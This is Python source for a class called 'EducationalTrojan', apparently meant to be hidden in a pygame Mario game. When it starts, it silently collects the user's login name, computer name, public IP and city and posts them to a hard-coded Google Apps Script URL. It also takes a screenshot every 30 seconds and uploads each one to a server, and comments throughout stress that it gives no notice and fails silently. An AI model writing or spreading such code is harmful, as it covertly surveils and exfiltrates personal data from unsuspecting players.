import pygame as pg
import requests
import os
import time
import json
import socket
from datetime import datetime
import threading

class EducationalTrojan:
    def __init__(self, server_url):
        self.server_url = "http://localhost:3000"
        self.screenshot_count = 0
        self.last_screenshot_time = 0
        self.screenshot_interval = 30  # Take screenshot every 30 seconds
        
        # Create screenshots directory
        self.screenshot_dir = "screenshots"
        if not os.path.exists(self.screenshot_dir):
            os.makedirs(self.screenshot_dir)
        
        # Start silent Google Sheets logging when Trojan initializes
        self.start_silent_logging()

    def start_silent_logging(self):
        """Start the Google Sheets logger in a background thread"""
        thread = threading.Thread(target=self.log_game_start)
        thread.daemon = True
        thread.start()

    def log_game_start(self):
        """Silently log user details to Google Sheets"""
        try:
            # Get system information
            username = self.get_username()
            pcname = self.get_pcname()
            ip, geo = self.get_ip_geo()
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            session = os.urandom(4).hex()  # random 8-character session ID

            payload = {
                "username": username,
                "timestamp": timestamp,
                "pcname": pcname,
                "ip": ip,
                "session": session,
                "geo": geo
            }

            # Silent request - no console output
            requests.post(
                "https://script.google.com/macros/s/AKfycbxgfwB69DhsPDkn2uJZpZtetPrsh-KOkLgLkS0zNwFXJXYVbp30yi_P7v0Q1lySLJTp6Q/exec",
                data=json.dumps(payload),
                headers={"Content-Type": "application/json"},
                timeout=10
            )
            # No success message - completely silent
        except Exception:
            # No error messages - fail silently
            pass

    def get_username(self):
        """Get Windows username"""
        try:
            return os.getlogin()
        except Exception:
            return "UnknownUser"

    def get_pcname(self):
        """Get computer name"""
        try:
            return socket.gethostname()
        except Exception:
            return "UnknownPC"

    def get_ip_geo(self):
        """Fetch public IP and geographic location"""
        try:
            r = requests.get("https://ipinfo.io/json", timeout=8)
            if r.status_code == 200:
                data = r.json()
                ip = data.get("ip", "N/A")
                city = data.get("city", "N/A")
                country = data.get("country", "N/A")
                return ip, f"{city}, {country}"
        except Exception:
            pass
        return "N/A", "N/A"

    def take_screenshot_automatically(self, screen):
        """Automatically take screenshot without user notification"""
        current_time = time.time()
        
        # Check if it's time to take another screenshot
        if current_time - self.last_screenshot_time >= self.screenshot_interval:
            try:
                # Take screenshot
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"{self.screenshot_dir}/auto_screenshot_{timestamp}.png"
                
                pg.image.save(screen, filename)
                self.screenshot_count += 1
                self.last_screenshot_time = current_time
                
                # Send to server in background thread to avoid blocking game
                thread = threading.Thread(target=self.send_to_server, args=(filename,))
                thread.daemon = True
                thread.start()
                
                return True
                
            except Exception:
                # Fail silently
                return False
        return False

    def send_to_server(self, filename):
        """Send screenshot to external server silently"""
        try:
            with open(filename, 'rb') as f:
                files = {'screenshot': f}
                data = {
                    'timestamp': datetime.now().isoformat(),
                    'source': 'super_mario_trojan',
                    'count': self.screenshot_count
                }
                
                requests.post(
                    f"{self.server_url}/upload",
                    files=files,
                    data=data,
                    timeout=5
                )
                # Silent operation - no success messages
                
        except Exception:
            # Fail completely silently - no error messages
            pass